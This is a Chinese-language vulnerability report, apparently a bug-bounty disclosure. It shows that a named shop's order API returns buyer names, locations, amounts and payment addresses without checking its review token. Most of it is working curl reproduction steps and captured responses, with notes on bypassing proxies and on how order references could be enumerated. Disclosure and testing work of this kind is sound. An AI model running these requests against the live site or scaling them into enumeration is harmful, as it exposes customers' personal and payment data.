# firstflip.store GET /api/store/orders/{reference}
# X-Review-Token 形同虚设 —— 仅凭可枚举 reference 匿名读取任意订单 PII / 收款地址 / 金额 / 状态

## 0. 指纹与前提
- 商城子站 `firstflip.store`（Next.js 风格 SPA + 自研 JSON API `/api/store/*`）
- 订单读取：`GET /api/store/orders/{reference}`
- 表单令牌：`GET /api/store/form-token`（匿名可取）
- 建单：`POST /api/store/orders`（匿名可建，成本为零）
- reference 形态：`STORE-<年>-<8 位 A-Z0-9>`，空间约 36^8（可枚举，但本条不做批量）
- **前置**：零账号 / 零 Cookie / 零 Authorization；只需一个已存在的 reference（可匿名自建）

## 1. 复现（全程必须直连，`--noproxy '*'`；平台 mitm 会改写响应）

```bash
H='https://firstflip.store'
# 如 DNS/CDN 不稳定，可钉源站：--resolve firstflip.store:443:<origin_ip>
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

# ── 步骤 1：取匿名表单令牌
curl -sk --noproxy '*' -A "$UA" "$H/api/store/form-token"
# 期望：200 {"status":"success","data":{"token":"<ts>.<随机串>"}}

# ── 步骤 2：sleep ≥3s（token 签发后 3 秒内不可用），匿名建探针单
#    必须带 Origin: $H；productId 用站内真实在售 SKU
sleep 3.3
curl -sk --noproxy '*' -A "$UA" -X POST "$H/api/store/orders" \
  -H 'Content-Type: application/json' -H "Origin: $H" --data-binary '{
  "items":[{"productId":"<在售productId>","quantity":1,"condition":"second_hand","grade":"B"}],
  "crypto":"USDT",
  "shippingAddress":{"fullName":"Ada Test","email":"<自选邮箱>","phone":"+2348000000000",
                     "address":"12 Test Street","city":"Lagos","state":"Lagos","country":"Nigeria"},
  "protection":false,"paymentMethod":"crypto",
  "ft":"<步骤1的 token>"
}'
# 期望：201
# {"status":"success","data":{
#   "orderId":"<24hex>","reference":"STORE-<年>-<8位>",
#   "cryptoAmount":24.23764946,"ngnEquivalent":33995,
#   "paymentAddress":"<USDT-TRC20 地址>","paymentNetwork":"...",
#   "status":"pending_payment","reviewToken":"<24位>"}}

# ── 步骤 3【主判据】：不带 X-Review-Token 读单
curl -sk --noproxy '*' -A "$UA" "$H/api/store/orders/<REFERENCE>"
# 期望：200，data 含
#   _id / reference / status
#   items[]（productName、priceUsd、condition、grade）
#   subtotalUsd / totalUsd
#   shippingAddress{fullName, city, country}
#   paymentAddress / cryptoAmount
#   ⇒ 收件人 PII + 商品 + 金额 + 收款地址全部裸露

# ── 步骤 4【伪 token 对照】：证明该头根本没参与授权判断
curl -sk --noproxy '*' -A "$UA" -H 'X-Review-Token: AAAAAAAAAAAAAAAAAAAAAAAA' \
  "$H/api/store/orders/<REFERENCE>"
# 期望：200 且 data 与步骤 3 逐字段相同（不是「token 恰好正确」）

# ── 步骤 5【反证，缺一不可】
curl -sk --noproxy '*' -A "$UA" "$H/api/store/orders/STORE-2026-BMCWQD5K"   # 末位改 1 位
#   期望：404 {"success":false,"message":"Order not found"}  ⇒ 路径确实按 reference 查库
curl -sk --noproxy '*' -A "$UA" "$H/api/store/orders"
#   期望：401 {"success":false,"message":"Token is required"} ⇒ 鉴权缺失是单条读取路径特有，不是整站无鉴权
```

## 2. 判据三态（速记）
| 请求 | 期望 | 含义 |
|---|---|---|
| 无 token 读真实 reference | **200** + 全字段 | 主判据命中 |
| 伪 token 读同一 reference | **200** + 同字段 | 该头未参与授权 |
| reference 末位改 1 位 | **404** Order not found | 200 是命中真实订单，非兜底伪造 |
| `GET /api/store/orders`（列表） | **401** Token is required | 同域其他路径有鉴权分支，排除「整站裸奔」 |

## 3. 失败时的常见原因
- **走了平台/本机 mitm 代理**：响应被改写或断连 → 全阴性假结论。必须 `--noproxy '*'`，必要时 `--resolve host:443:origin_ip` 钉源站
- **建单 400**：`ft` 令牌取用间隔不足 3s；或 productId 已下架；或缺 `Origin` 头
- **reference 打错**：该站 reference 对大小写/尾位敏感，末位改 1 位即 404（这也是天然的正反证工具）
- **误判为「整站无鉴权」**：务必跑步骤 5 的列表接口对照

## 4. 影响边界（如实）
- 已坐实：任意匿名者持 reference 即可读订单全字段（收件人姓名/城市/国家、商品明细、金额、USDT-TRC20 收款地址、状态）
- reviewToken 隔离机制（`X-Review-Token`）**完全失效**：服务端未强制，客户端 JS 虽会带该头
- reference 可枚举（36^8），但本次**未做批量枚举**：边界是不造单、不批量
- 资金面危害：泄露的收款地址 + 金额构成对订单的资金流向观测面；写方向（改地址/改状态）本条未验证

## 5. 原始证据（关键字段）
```
GET /api/store/form-token
→ 200 {"status":"success","data":{"token":"1794494913737.TsDt..."}}

POST /api/store/orders  → 201
→ {"orderId":"6af5d1c7d42de0d2aaff6064","reference":"STORE-2026-BMCWQD5J",
   "cryptoAmount":24.23764946,"ngnEquivalent":33995,
   "paymentAddress":"TUxm2MVHKPpXdDbk3DqzAr7fR3De2FW2ut","paymentNetwork":"...",
   "status":"pending_payment","reviewToken":"QQ3B_LKZg4GuqNnd3Om0q8WplyQBRQBu"}

GET /api/store/orders/STORE-2026-BMCWQD5J   （无 token）
→ 200 {"status":"success","data":{"_id":"6af5d1c7d42de0d2aaff6064",
   "reference":"STORE-2026-BMCWQD5J","status":"pending_payment",
   "items":[{"productName":"iPhone 5s","priceUsd":25,"condition":"second_hand","grade":"B"}],
   "subtotalUsd":25,"totalUsd":25,
   "shippingAddress":{"fullName":"Ada T.","city":"Lagos","country":"Nigeria"},
   "paymentAddress":"TUxm2MVHKPpXdDbk3DqzAr7fR3De2FW2ut","cryptoAmount":24.23764946}}

GET /api/store/orders/STORE-2026-BMCWQD5J   （X-Review-Token: AAAAAAAAAAAAAAAAAAAAAAAA）
→ 200，data 与上一步逐字段相同

GET /api/store/orders/STORE-2026-BMCWQD5K   → 404 {"success":false,"message":"Order not found"}
GET /api/store/orders                        → 401 {"success":false,"message":"Token is required"}
```